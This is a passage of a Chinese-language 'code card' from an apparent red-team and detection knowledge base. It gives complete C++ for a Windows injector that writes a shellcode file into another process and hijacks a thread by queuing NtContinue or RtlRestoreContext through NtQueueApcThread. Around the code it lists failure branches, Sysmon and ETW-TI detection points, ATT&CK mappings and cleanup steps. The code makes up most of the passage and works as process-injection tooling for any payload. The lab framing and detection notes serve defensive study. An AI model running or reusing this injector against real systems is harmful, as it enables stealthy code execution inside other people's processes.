        DWORD want = static_cast<DWORD>(std::min<size_t>(4096, payload.size() - off));
        DWORD got = 0;
        // 读取不足期望字节说明文件在读取中被截断，按 E_VERIFY 拒绝
        if (!ReadFile(h, payload.data() + off, want, &got, nullptr) || got != want) {
            DWORD e = GetLastError(); CloseHandle(h);
            throw CardError(3, "E_VERIFY", "SHELLCODE_FILE short read: " + winErr(e));
        }
        off += got;
    }
    CloseHandle(h);
    // 只记录长度，不输出载荷内容、哈希或前若干字节
    emitLog(1, "INFO", "payload.read", 0, "harness test bytes loaded",
            nullptr, static_cast<long long>(payload.size()));
    return payload;
}
```
条件：见卡头前提；`<SHELLCODE_FILE>` 为自备无害测试桩，1 B–64 KiB；载荷必须自行恢复原上下文或 `ExitThread`，不得直接 `ret`。
检测/噪声：`CreateFileW`/`ReadFile` 读取调用方目录内测试字节文件，无目标进程改动；`payload.read` 只记录 `bytes` 长度。

### 9. 远程代码区与可写栈区分配

本段在目标进程内用 `VirtualAllocEx` 分配代码区（先 `PAGE_READWRITE` 写入测试载荷，再用 `VirtualProtectEx` 收紧为 `PAGE_EXECUTE_READ`，缩短 RWX 窗口），并按 `--stack-mode` 分配 64 KiB 可写栈或留空由目标线程原栈填充；所有分配块登记到 `RemoteCleanup`。

```cpp
// NtContinue上下文恢复注入.cpp 第 9/13 段：远程代码区与可写栈区分配
// RemoteLayout：记录远程代码区、可写栈区与最终 Rsp；StackRsp=0 表示复用目标线程原栈。
struct RemoteLayout {
    PVOID Code = nullptr;
    SIZE_T CodeSize = 0;
    PVOID Stack = nullptr;
    SIZE_T StackSize = 0;
    DWORD64 StackRsp = 0;
    DWORD CodeProtect = PAGE_READWRITE;
};
// allocateRemote：向目标进程分配并写入测试载荷，按需分配可写栈；输入 Options、目标句柄、载荷与清理守卫。
// 失败分支：VirtualAllocEx 遇 ERROR_ACCESS_DENIED 归 E_PERM(4)，其余归 E_INTERNAL(2)；
// WriteProcessMemory 写入长度不符归 E_VERIFY(3)；已分配块由 cleanup 析构统一释放。
RemoteLayout allocateRemote(const Options& o, const TargetHandles& t,
                            const std::vector<BYTE>& payload, RemoteCleanup& cleanup) {
    RemoteLayout layout;
    layout.CodeSize = payload.size();
    // 先以 PAGE_READWRITE 分配，写完并收紧为 PAGE_EXECUTE_READ 后才排队 APC
    layout.Code = VirtualAllocEx(t.Process, nullptr, layout.CodeSize,
                                 MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!layout.Code) {
        DWORD e = GetLastError();
        throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2,
                        e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                        "VirtualAllocEx(code) failed: " + winErr(e));
    }
    cleanup.track(layout.Code, layout.CodeSize, "code");
    SIZE_T written = 0;
    if (!WriteProcessMemory(t.Process, layout.Code, payload.data(), payload.size(), &written) ||
        written != payload.size())
        throw CardError(3, "E_VERIFY", "WriteProcessMemory(code) wrote partial bytes");
    DWORD oldProtect = PAGE_READWRITE;
    // 收紧为 RX：观测面是「私有页 RW→RX」翻转，而非长期保留 RWX
    if (!VirtualProtectEx(t.Process, layout.Code, layout.CodeSize, PAGE_EXECUTE_READ, &oldProtect)) {
        DWORD e = GetLastError();
        throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2,
                        e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                        "VirtualProtectEx(RX) failed: " + winErr(e));
    }
    layout.CodeProtect = PAGE_EXECUTE_READ;
    emitLog(1, "INFO", "remote.written", 0, "test payload written and code page set RX",
            nullptr, static_cast<long long>(written));
    if (o.stackMode == StackMode::Alloc) {
        layout.StackSize = kRemoteStackBytes;
        layout.Stack = VirtualAllocEx(t.Process, nullptr, layout.StackSize,
                                      MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!layout.Stack) {
            DWORD e = GetLastError();
            throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2,
                            e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                            "VirtualAllocEx(stack) failed: " + winErr(e));
        }
        cleanup.track(layout.Stack, layout.StackSize, "stack");
        // x64 Microsoft ABI 要求函数入口 Rsp % 16 == 8；取栈底前 16 字节对齐地址再置 +8
        DWORD64 base = reinterpret_cast<DWORD64>(layout.Stack);
        layout.StackRsp = ((base + layout.StackSize - 16) & ~15ULL) + 8ULL;
        // 清零栈顶 64 字节，确保载荷不会直接 ret 到可猜测的返回地址
        BYTE zeros[64] = {};
        SIZE_T stackWritten = 0;
        if (!WriteProcessMemory(t.Process,
                reinterpret_cast<PVOID>(base + layout.StackSize - sizeof(zeros)),
                zeros, sizeof(zeros), &stackWritten) || stackWritten != sizeof(zeros))
            throw CardError(3, "E_VERIFY", "WriteProcessMemory(stack) failed");
        emitLog(1, "INFO", "remote.allocated", 0, "writable remote stack allocated",
                nullptr, static_cast<long long>(layout.StackSize));
    }
    return layout;
}
```
条件：见卡头前提；代码区为 `MEM_PRIVATE` 私有页且写入后收紧为 `PAGE_EXECUTE_READ`；`--stack-mode alloc` 另开 64 KiB `PAGE_READWRITE` 栈，`--stack-mode thread` 此时 `StackRsp=0`，由下一段从真实上下文取原栈指针。
检测/噪声：ETW-TI 可见 `NtAllocateVirtualMemory`、`NtWriteVirtualMemory`、`NtProtectVirtualMemory`（RW→RX）；Sysmon 无通用私有页写入事件，需结合 `ProcessAccess`（10）与内存扫描；`remote.written`/`remote.allocated` 只记长度。

### 10. `CONTEXT` 结构构造与真实上下文拷贝

本段按 `--context-source` 决定是否先 `NtGetContextThread` 拷贝真实上下文，再置 `ContextFlags=CONTEXT_ALL`（或 `CONTEXT_FULL`）、`Rip=shellcode`、`Rsp` 指向可写栈，并按 `fresh` 模式填写 x64 用户态段选择子与 `EFlags`；拷贝模式保留原段寄存器与 FPU/MxCsr，降低崩溃概率。

```cpp
// NtContinue上下文恢复注入.cpp 第 10/13 段：CONTEXT 结构构造与真实上下文拷贝
// chooseContextFlags：按选项返回 CONTEXT_ALL（清单默认）或 CONTEXT_FULL；CONTEXT_ALL 含调试寄存器。
DWORD chooseContextFlags(const Options& o) {
    return o.contextFlags == ContextFlagsMode::All ? CONTEXT_ALL : CONTEXT_FULL;
}
// buildContext：构造供 NtContinue/RtlRestoreContext 恢复的 CONTEXT；输入选项、ntdll API、目标句柄与远程布局。
// 输出 ctx 与 usedRealContext（是否成功拷贝目标线程真实上下文）；失败分支：NtGetContextThread 返回非 0 归 E_VERIFY(3)。
CONTEXT buildContext(const Options& o, const NtdllApi& api, const TargetHandles& t,
                     const RemoteLayout& layout, bool& usedRealContext) {
    CONTEXT ctx{};
    usedRealContext = false;
    // 默认 thread 模式：先取得真实上下文，保留段寄存器、FPU 与栈指针，仅改写 Rip/Rsp
    if (o.contextSource == ContextSource::Thread) {
        CONTEXT real{};
        real.ContextFlags = CONTEXT_FULL;
        NTSTATUS st = api.NtGetContextThread(t.Thread, &real);
        if (st != 0) {
            emitLog(3, "ERROR", "context.built", 3, "NtGetContextThread failed",
                    ntErr(st).c_str());
            throw CardError(3, "E_VERIFY", "NtGetContextThread failed");
        }
        ctx = real;
        usedRealContext = true;
    }
    // 清单约定 ContextFlags=CONTEXT_ALL；零初始化时 Dr0-Dr7 全为 0，会清除硬件断点
    ctx.ContextFlags = chooseContextFlags(o);
    // Rip 指向远程私有页的测试载荷入口；CET IBT 下该入口须含 ENDBR64，否则触发 #CP
    ctx.Rip = reinterpret_cast<DWORD64>(layout.Code);
    // 栈模式 alloc 使用远程可写栈，thread 模式沿用刚才捕获的原 Rsp
    if (layout.StackRsp != 0) ctx.Rsp = layout.StackRsp;
    // 对齐校验：x64 函数入口期望 Rsp % 16 == 8；不满足时记 WARN 但仍保留调用方选择
    if (ctx.Rsp % 16 != 8)
        emitLog(2, "WARN", "context.built", 0, "Rsp not 16-byte aligned for x64 ABI");
    if (o.contextSource == ContextSource::Fresh) {
        // 仅零初始化上下文填写典型 x64 用户态段选择子；IF=1 且 bit1 保留位置 1
        ctx.SegCs = 0x33; ctx.SegSs = 0x2B;
        ctx.SegDs = 0x2B; ctx.SegEs = 0x2B; ctx.SegFs = 0x53; ctx.SegGs = 0x2B;
        ctx.EFlags = 0x202;
        ctx.MxCsr = 0x1F80;
    }
    // 日志只记结构长度与来源，不输出任何寄存器值或绝对地址
    emitLog(1, "INFO", "context.built", 0,
            std::string("CONTEXT built: ") + (usedRealContext ? "copied real context" : "fresh context"),
            nullptr, static_cast<long long>(sizeof(CONTEXT)));
    return ctx;
}
```
条件：见卡头前提；`--context-source thread` 另需 `THREAD_GET_CONTEXT`（已在 `openTarget` 请求）；`--context-flags all` 会恢复 `Dr0–Dr7`，真实上下文拷贝可避免清零硬件断点；`CONTEXT_ALL` 若被目标版本拒绝可切 `--context-flags full` 对照。
检测/噪声：ETW-TI 可见 `NtGetContextThread` 读取目标线程上下文；`NtContinue` 恢复上下文本身由内核/ETW-TI 观测，日志不含寄存器值。

### 11. 远程 `CONTEXT` 写入与 APC 排队

本段把构造好的 `CONTEXT` 写入目标进程 `PAGE_READWRITE` 页，再按 `--mode` 调用 `NtQueueApcThread` 排入 `ntdll!NtContinue` 或 `ntdll!RtlRestoreContext`；重点核对 APC 三参数位与两个例程签名的对应关系，以及 `NtQueueApcThread` 返回码的归类。

```cpp
// NtContinue上下文恢复注入.cpp 第 11/13 段：远程 CONTEXT 写入与 APC 排队
// writeRemoteContext：在目标内分配 sizeof(CONTEXT) 的可写页并写入 ctx，登记到 cleanup；返回远程 CONTEXT 地址。
// 失败分支：VirtualAllocEx 权限错误 E_PERM(4)、其他 E_INTERNAL(2)；写入长度不符 E_VERIFY(3)。
PVOID writeRemoteContext(const TargetHandles& t, const CONTEXT& ctx, RemoteCleanup& cleanup) {
    PVOID remote = VirtualAllocEx(t.Process, nullptr, sizeof(CONTEXT),
                                  MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remote) {
        DWORD e = GetLastError();
        throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2,
                        e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                        "VirtualAllocEx(context) failed: " + winErr(e));
    }
    cleanup.track(remote, sizeof(CONTEXT), "context");
    SIZE_T written = 0;
    if (!WriteProcessMemory(t.Process, remote, &ctx, sizeof(CONTEXT), &written) ||
        written != sizeof(CONTEXT))
        throw CardError(3, "E_VERIFY", "WriteProcessMemory(context) wrote partial bytes");
    emitLog(1, "INFO", "remote.context_written", 0, "remote CONTEXT written",
            nullptr, static_cast<long long>(written));
    return remote;
}
// queueApc：用 NtQueueApcThread 把 NtContinue 或 RtlRestoreContext 排入目标线程 APC 队列。
// x64 APC 参数位：rcx=NormalContext、rdx=SystemArgument1、r8=SystemArgument2；
//   NtContinue(PCONTEXT, BOOLEAN)  ← rcx=remoteCtx, rdx=(PVOID)FALSE(TestAlert=FALSE)。
//   RtlRestoreContext(PCONTEXT, PEXCEPTION_RECORD) ← rcx=remoteCtx, rdx=nullptr（第三参被忽略）。
// 返回 NTSTATUS；失败按状态映射为 CardError(4,"E_PERM") 或 CardError(3,"E_VERIFY")。
NTSTATUS queueApc(const Options& o, const NtdllApi& api, const TargetHandles& t, PVOID remoteCtx) {
    PFN_APC_ROUTINE routine = nullptr;
    PVOID arg1 = nullptr;
    const char* name = "";
    if (o.mode == InjectMode::NtContinueMode) {
        // 默认路径：NtContinue 的 rdx 为 TestAlert，FALSE 表示恢复上下文时不额外测试告警
        routine = reinterpret_cast<PFN_APC_ROUTINE>(api.NtContinue);
        arg1 = static_cast<PVOID>(FALSE);
        name = "ntdll!NtContinue";
    } else {
        // 变体：rdx 为 ExceptionRecord；x64 下是否经展开逻辑按目标 Windows 版本核对
        routine = reinterpret_cast<PFN_APC_ROUTINE>(api.RtlRestoreContext);
        arg1 = nullptr;
        name = "ntdll!RtlRestoreContext";
    }
    NTSTATUS st = api.NtQueueApcThread(t.Thread, routine, remoteCtx, arg1, nullptr);
    std::string msg = std::string("NtQueueApcThread queued ") + name;
    emitLog(st == 0 ? 1 : 3, st == 0 ? "INFO" : "ERROR", "apc.queued",
            st == 0 ? 0 : 3, msg, st == 0 ? nullptr : ntErr(st).c_str(),
            static_cast<long long>(sizeof(CONTEXT)));
    if (st != 0) {
        if (st == kStatusAccessDenied) throw CardError(4, "E_PERM", "NtQueueApcThread denied");
        throw CardError(3, "E_VERIFY", "NtQueueApcThread failed");
    }
    return st;
}
```
条件：见卡头前提；目标线程须在排队后进入可告警等待；`THREAD_SET_CONTEXT` 是排队 APC 的必要权限；`STATUS_THREAD_IS_TERMINATING` 表示目标线程已结束，按 `E_VERIFY(3)` 退出。
检测/噪声：ETW-TI 可见 `NtQueueApcThread`，其 `ApcRoutine` 为 `ntdll!NtContinue` 或 `ntdll!RtlRestoreContext`；Sysmon 8 不覆盖跨进程 APC，需与 `ProcessAccess`（10）关联；`apc.queued` 只记例程名与 `CONTEXT` 大小。

### 12. APC 触发轮询与失败分支观测

本段在 `--wait-ms` 内以 `NtGetContextThread(CONTEXT_CONTROL)` 只读轮询目标线程 `Rip` 是否进入远程代码区，并检测目标线程是否已退出；同时写明 `STATUS_INVALID_CONTEXT`、CET IBT `#CP`、线程无告警等待三类失败分支为何不会体现在 `NtQueueApcThread` 返回值中。

```cpp
// NtContinue上下文恢复注入.cpp 第 12/13 段：APC 触发轮询与失败分支观测
// observeApc：在 o.waitMs 内每 kPollIntervalMs 只读查询目标线程 Rip，判断是否进入远程代码区。
// 返回 true 表示观测到 Rip 落入代码区（APC 已触发）；false 表示超时或线程退出（APC 未触发/未完成）。
// 注意：NtContinue 内部的 STATUS_INVALID_CONTEXT 与 CET IBT 的 #CP 属于目标线程执行期异常，
//       不会经 NtQueueApcThread 返回给注入器，须由 ETW-TI 与目标端异常观测确认。
bool observeApc(const Options& o, const NtdllApi& api, const TargetHandles& t,
                const RemoteLayout& layout) {
    DWORD64 codeBegin = reinterpret_cast<DWORD64>(layout.Code);
    DWORD64 codeEnd = codeBegin + layout.CodeSize;
    auto deadline = std::chrono::steady_clock::now() + std::chrono::milliseconds(o.waitMs);
    while (std::chrono::steady_clock::now() < deadline) {
        CONTEXT cur{};
        cur.ContextFlags = CONTEXT_CONTROL;
        NTSTATUS st = api.NtGetContextThread(t.Thread, &cur);
        if (st == 0 && cur.Rip >= codeBegin && cur.Rip < codeEnd) {
            emitLog(1, "INFO", "apc.observed", 0,
                    "target RIP entered remote code region; APC executed");
            return true;
        }
        // 目标线程结束则停止轮询，并区分「无告警等待」与「线程已退出」
        if (WaitForSingleObject(t.Thread, 0) == WAIT_OBJECT_0) {
            emitLog(2, "WARN", "apc.not_triggered", 0,
                    "target thread exited before APC delivery");
            return false;
        }
        Sleep(kPollIntervalMs);
    }
    emitLog(2, "WARN", "apc.not_triggered", 0,
            "APC not observed; target thread may not be in an alertable wait");
    return false;
}
```
条件：见卡头前提；`--wait-ms` 为轮询上限（1–60000，默认 3000），轮询本身不挂起目标线程；`RtlRestoreContext` 变体或载荷快速 `ExitThread` 时可能错过 `Rip` 窗口，未观测到不等于未执行。
检测/噪声：轮询期间的 `NtGetContextThread` 为只读查询（ETW-TI 可见）；`apc.not_triggered` 是超时/线程退出提示，不代表注入器退出码非 0；`STATUS_INVALID_CONTEXT` 与 CET `#CP` 需目标端遥测确认。

### 13. 主流程编排与 `main` 异常兜底

本段在 `run` 中按 x64 校验 → 参数解析 → 配置合并 → ntdll 解析 → `--selftest`/`--dry-run` 分支 → 目标打开 → 载荷读取 → 远程分配 → 上下文构造 → APC 排队 → 触发观测 → 清理的顺序编排，并在 `main` 中把 `CardError` 与未预期异常统一映射为 D02 退出码 0–4 与 `fatal` 日志。

```cpp
// NtContinue上下文恢复注入.cpp 第 13/13 段：主流程编排与 main 异常兜底
// run：主流程编排；输入 argc/argv，返回 D02 退出码 0–4；任何阶段失败以 CardError 抛出。
// 资源顺序：RemoteCleanup 在 closeTarget 之前析构，保证 VirtualFreeEx 时目标句柄仍有效。
int run(int argc, char** argv) {
    SYSTEM_INFO si{}; GetSystemInfo(&si); (void)si;
#ifndef _WIN64
    // 32 位构建的 CONTEXT 布局与 APC 参数位均与本卡不符，直接拒绝
    throw CardError(3, "E_VERIFY", "x64 build required");
#endif
    Options o = parseArgs(argc, argv);
    if (o.help) { usage(); return 0; }
    loadConfig(o);
    NtdllApi api = resolveNtdll();
    if (o.selftest) { runSelftest(o, api); return 0; }
    // --dry-run：只读打开目标句柄与缓解策略，不分配、不写入、不排队 APC
    if (o.dryRun) {
        TargetHandles t = openTarget(o);
        emitLog(1, "INFO", "dryrun.ok", 0,
                "read-only target check passed; mitigations=" + std::to_string(t.Mitigations));
        closeTarget(t);
        return 0;
    }
    TargetHandles t = openTarget(o);
    std::vector<BYTE> payload = readShellcode(o.shellcodeFile);
    RemoteCleanup cleanup;
    cleanup.Process = t.Process;
    RemoteLayout layout = allocateRemote(o, t, payload, cleanup);
    bool usedReal = false;
    CONTEXT ctx = buildContext(o, api, t, layout, usedReal);
    PVOID remoteCtx = writeRemoteContext(t, ctx, cleanup);
    queueApc(o, api, t, remoteCtx);
    bool fired = observeApc(o, api, t, layout);
    // 已进入远程代码区时保留全部远程页，避免释放正在执行的代码与栈
    if (fired) cleanup.KeepAll = true;
    // 守卫析构在 closeTarget 之前，释放或记录延迟释放
    cleanup.releaseAll();
    closeTarget(t);
    emitLog(1, "INFO", "inject.done", 0,
            fired ? "APC delivered; remote pages deferred" : "APC not triggered; rolled back");
    return 0;
}
}  // namespace
// main：入口；调用 run 并把 CardError、标准异常与未知异常统一映射为 D02 退出码与 fatal JSONL。
// 受控错误原样透传 code 与「shortCode: detail」；未预期标准异常归 E_INTERNAL(2)，未知异常不泄漏内容。
int main(int argc, char** argv) {
    try { return run(argc, argv); }
    catch (const CardError& e) {
        emitLog(3, "ERROR", "fatal", e.code, "aborted",
                (std::string(e.shortCode) + ": " + e.detail).c_str());
        return e.code;
    } catch (const std::exception& e) {
        emitLog(3, "ERROR", "fatal", 2, "aborted: unexpected exception", e.what());
        return 2;
    } catch (...) {
        emitLog(3, "ERROR", "fatal", 2, "aborted: unknown exception");
        return 2;
    }
}
```
条件：见卡头前提；`--selftest` 与 `--dry-run` 不写目标内存；正式路径须目标线程进入可告警等待且载荷不直接 `ret`；`cleanup.releaseAll()` 在 `closeTarget` 之前完成。
检测/噪声：完整路径产生 `ProcessAccess`(10)、`VirtualAllocEx`/`WriteProcessMemory`/`VirtualProtectEx`、`NtQueueApcThread`、`NtContinue` 与 `VirtualFreeEx`（未触发时）等遥测；`inject.done` 与 `fatal` 只记状态与短码，不含寄存器值、绝对地址或载荷内容。

## 预期行为与失败分支

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` | 打印用法，不解析配置、不打开目标 | 0 | `E_OK` |
| `--selftest` | 只做四层配置合并、`System32 ntdll` 导出与 `CONTEXT` 布局/偏移核对，`stdout` 输出 `selftest ok: ... no_memory_write=1` | 0 | `E_OK`（`selftest.begin`/`selftest.ok`） |
| `--dry-run` | 只读打开 `<TARGET_PID>`/`<TARGET_TID>` 核对位宽、会话、关键进程与 CFG/ACG/CIG 位标记，不写内存 | 0 | `E_OK`（`dryrun.ok`） |
| 正常 `NtContinue` APC 路径 | 写测试载荷（RW→RX）与可写栈 → 写 `CONTEXT_ALL` → `NtQueueApcThread(ntdll!NtContinue, remoteCtx, FALSE, nullptr)` → 目标线程可告警时 `Rip` 进入代码区 | 0 | `E_OK`（`apc.queued`/`apc.observed`/`cleanup.deferred`） |
| `RtlRestoreContext` 变体（`--mode rtlrestore`） | APC 参数位为 `rcx=remoteCtx`、`rdx=nullptr`；x64 下是否经展开逻辑随 Windows 版本变化，须按版本核对后再用 | 0 | `E_OK`（`apc.queued`/`apc.observed`） |
| 目标线程无告警等待或已退出 | `NtQueueApcThread` 可成功，但 APC 未投递；轮询超时后 `VirtualFreeEx` 回滚三块远程页 | 0 | `E_OK`（`apc.not_triggered`/`cleanup.ok`），退出码 0 表示注入器流程完成而非载荷已执行 |
| `NtContinue` 返回 `STATUS_INVALID_CONTEXT`（`0xC000000D`） | 由 APC 例程内部产生，不经 `NtQueueApcThread` 回传；目标线程上下文恢复失败，需查 ETW-TI/目标端异常 | 注入器不感知 | `fatal` 不出现；目标端异常遥测 |
| CET IBT 启用且 `Rip` 入口无 `ENDBR64` | 执行时触发 `#CP`（控制保护异常）；`RtlRestoreContext` 变体另受版本相关展开逻辑影响 | 注入器不感知 | 目标端异常遥测；`cleanup.deferred` 可能出现 |
| 载荷直接 `ret` | 远程栈顶已清零且无合成返回地址，目标线程跳到不可控地址崩溃 | 注入器不感知 | 目标端异常遥测；违反本卡载荷约定 |
| `OpenProcess`/`OpenThread` 或 `NtQueueApcThread` 拒绝访问 | 按权限错误退出，不写远程页 | 4 | `E_PERM`（`fatal`） |
| 目标为关键进程、WOW64(x86)、跨会话或 `ntdll` 不在 System32 | 只读核对阶段拒绝，不分配远程内存 | 3 | `E_VERIFY`（`fatal`） |
| `<SHELLCODE_FILE>` 不存在 / 空文件 / 超 64 KiB | 不存在按 `E_NOT_FOUND`，大小非法按 `E_VERIFY`，不分配远程内存 | 1 或 3 | `E_NOT_FOUND` / `E_VERIFY` |
| 显式 `--config` 不存在或不可读 | 不继续合并，退出 1（拒绝访问退出 4） | 1 或 4 | `E_ARG` / `E_PERM` |
| JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、尾随内容、超 1 MiB | 文件层拒绝 | 3 | `E_JSON` |
| 参数未知或缺值、枚举非法、`--stack-mode thread` 未显式放行、占位符越界 | 参数校验失败 | 1 | `E_ARG` |
| `VirtualAllocEx`/`WriteProcessMemory`/`VirtualProtectEx`/`NtGetContextThread` 失败 | 由 `RemoteCleanup` 释放已登记远程页并退出 | 2、3 或 4 | `E_INTERNAL` / `E_VERIFY` / `E_PERM` |

## 对应检测观测

以下观测点按库内 [进程注入家族检测映射](../../../检测响应/内存与执行环境/进程注入家族/检测映射.md) 第 1、2、5 节与 [睡眠混淆与内存加密检测映射](../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/检测映射.md) 第 1、3、5 节整理，并参考库内 [QueueUserAPC注入](../../../检测响应/免杀与终端规避/代码卡/注入/QueueUserAPC注入.md) 的 APC 对照；本卡只做文档核对，**未在实机采集事件**，事件号与字段名以目标 Windows 版本 manifest 为准，规则名与阈值**写卡时回填**。

- **跨进程句柄与内存写入（Sysmon + ETW-TI）**：`OpenProcess` 先以 `PROCESS_QUERY_LIMITED_INFORMATION` 只读打开，再以 `PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ`（`0x28`）打开；`OpenThread` 请求 `THREAD_SET_CONTEXT | THREAD_GET_CONTEXT`（`0x38`）。Sysmon 10（`ProcessAccess`）记录 `SourceImage`、`TargetImage`、`GrantedAccess`、`CallTrace`；`0x28` 与 `0x38` 组合是 APC 上下文注入的前置信号。ETW-TI（`Microsoft-Windows-Threat-Intelligence`）可见 `NtAllocateVirtualMemory`、`NtWriteVirtualMemory`、`NtProtectVirtualMemory`（私有页 `RW→RX`），字段含 `BaseAddress`、`RegionSize`、`OldProtect`/`NewProtect` 及调用栈（需 Anti-Malware PPL/LightProtection 消费权限，普通会话收不到）。Sysmon 8（`CreateRemoteThread`）**不触发**：本卡不创建远线程。对应规则名与阈值**写卡时回填**。
- **APC 例程与上下文恢复（核心判据）**：ETW-TI `NtQueueApcThread` 事件可见 `ApcRoutine` 为 `ntdll!NtContinue` 或 `ntdll!RtlRestoreContext`、目标线程句柄与 `NormalContext` 指向非映像私有页；`NtContinue` 调用来源分析关注调用栈是否止于 `ntdll!NtContinue` 且 `ContextRecord` 来自本进程之外的 `MEM_PRIVATE` 页。线程 `Rip` 跳至非映像私有页（本卡用 `NtGetContextThread` 轮询同一现象作教学观测）可与 `VirtualQueryEx` 的 `MEM_PRIVATE` + `PAGE_EXECUTE_READ` 区域、`StartAddress` 不属于任何模块交叉印证。`NtGetContextThread` 读取真实上下文是辅助事件，单独出现不足以定性（调试器亦会调用）。对应规则名与阈值**写卡时回填**。
- **异常上下文修改与 CET 遥测**：`CONTEXT_ALL` 恢复全部寄存器（含 `Dr0–Dr7`），异常路径可能出现 `STATUS_INVALID_CONTEXT`；CET IBT 下 `Rip` 缺 `ENDBR64` 触发 `#CP`（控制保护异常），可与 Windows 安全日志/内核事件中的控制保护异常、进程/线程终止记录关联。`RtlRestoreContext` 变体是否经展开逻辑按版本核对，不能把单一调用栈形态当作固定判据。上述失败发生在目标线程内部，注入器侧日志不会出现对应错误码。
- **Sysmon 与 Windows 日志边界**：正常路径可见 Sysmon 1（`ProcessCreate`：`Image`、`CommandLine`、`ParentImage`、`Hashes`）与安全日志 4688；Sysmon 7（`ImageLoad`）不出现新模块（载荷在私有页执行，无 `LoadLibrary`）；Sysmon 25（`ProcessTampering`）通常不触发。字段与采集配置见 [Sysmon 日志采集 README](../../../检测响应/Sysmon日志采集/README.md)、[Windows 日志分析](../../../检测响应/Windows日志分析/README.md)，规则方向见 [Sigma 规则 README](../../../检测响应/Sigma规则/README.md)。
- **ATT&CK 回填与误报**：上下文恢复注入无独立子技术，归 **`T1055` Process Injection**（<https://attack.mitre.org/techniques/T1055/>）；本卡经 `NtQueueApcThread` 触发，按 APC 注入归 **`T1055.004` Asynchronous Procedure Call**（<https://attack.mitre.org/techniques/T1055/004/>）；若仅凭改写目标线程上下文与 `NtContinue` 跳转判定，亦可对照 `T1055.003` Thread Execution Hijacking（<https://attack.mitre.org/techniques/T1055/003/>）。库内 [T1055 进程注入子技术对照与关键命令注释](../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md) 与 [AtomicRedTeam T1055.004](../../../检测响应/内存驻留与进程执行/AtomicRedTeam/atomics/T1055.004/T1055.004.md) 给出子技术编号依据。误报面：调试器、动态插桩、合法进程黑客工具与游戏反作弊均可能使用 `OpenProcess`/`NtGetContextThread`/私有可执行页；应以「跨进程 `0x28`+`0x38` 句柄 + `NtQueueApcThread` 且 `ApcRoutine=ntdll!NtContinue` + `ContextRecord` 指向非映像私有页」多源关联，单条 `ProcessAccess` 不定性。本卡专属检测规则映射条目与具体规则名**写卡时回填**。

## 清理与回滚

- **未触发时的程序内回滚**：`NtQueueApcThread` 成功但 `observeApc` 未观测到 `Rip` 进入代码区时，`RemoteCleanup::releaseAll` 按后入先出顺序对 `CONTEXT` 页、可写栈页、代码页调用 `VirtualFreeEx(..., 0, MEM_RELEASE)`，输出 `cleanup.ok`；随后 `closeTarget` 关闭线程与进程句柄。任何中途 `CardError` 抛出的异常同样由守卫析构完成回滚。
- **已触发时的延迟释放**：观测到 `Rip` 进入远程代码区后，`cleanup.KeepAll = true`，记录 `cleanup.deferred`，**不释放**可能仍在执行的代码与栈页，避免目标进程崩溃。清理方式是结束自建靶进程（`Stop-Process -Id <TARGET_PID>` 仅对已确认的自有靶进程执行）或回滚隔离测试虚拟机快照；不得在目标存活时手工 `VirtualFreeEx` 已执行页。
- **文件与环境清理**：删除编译产物 `NtContinue上下文恢复注入.exe`、`.obj`、临时 `cskf.json`、重定向的 `stderr` 日志与自备 `<SHELLCODE_FILE>`；清除测试 shell 中临时设置的 `CSKF_CONFIG`、`CSKF_TARGET_PID`、`CSKF_TARGET_TID`、`CSKF_SHELLCODE_FILE`、`CSKF_LOG_LEVEL`（PowerShell `Remove-Item Env:CSKF_*`；Bash `unset`），核对 `Get-ChildItem Env:CSKF_*` 为空；若曾启用 Sysmon/ETW 采集，用备份配置恢复并停止自建会话、删除 `.etl`/`.evtx` 副本。
- **复验方法**：用 `--selftest` 只读核对 `ntdll` 导出与 `CONTEXT` 布局、用 `--dry-run` 只读核对目标权限与缓解策略；正式运行后检查 `stderr` 末条 `inject.done` 与 `cleanup.ok`/`cleanup.deferred`；对未触发路径用 `VirtualQueryEx` 复核目标进程内不再存在本卡分配的 `MEM_PRIVATE` 可执行页，确认句柄已关闭、靶进程仍存活。

## 来源与许可

### 库内文件

- [数据契约](../../../../项目文档/数据契约.md)（卡头、代码单元、收尾四节与写入边界）、[写作规范](../../../../项目文档/写作规范.md)（写法与详尽注释要求）。
- [代码卡组装公共约定](../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层注入、JSON Lines 字段、退出码 0–4 与依赖基线）、[RED-C2X-HANDOFF.md](../../../../RED-C2X-HANDOFF.md)（R-C2X-164 需求行与交付约定）。
- [进程注入家族检测映射](../../../检测响应/内存与执行环境/进程注入家族/检测映射.md)（APC 注入与 Early Bird 行、ETW-TI 与 Sysmon 覆盖及盲区）、[睡眠混淆与内存加密检测映射](../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/检测映射.md)（`NtContinue` APC 链与 `NtQueueApcThread` 判据）、[QueueUserAPC注入](../../../检测响应/免杀与终端规避/代码卡/注入/QueueUserAPC注入.md)（APC 触发与 `T1055.004` 对照）、[EarlyBird注入](../../../检测响应/免杀与终端规避/代码卡/注入/EarlyBird注入.md)（线程上下文改写对照）、[Ekko计时器](../../../检测响应/免杀与终端规避/代码卡/规避/sleep/Ekko计时器.md)（同进程 `NtContinue` 上下文链与返回槽约定）。
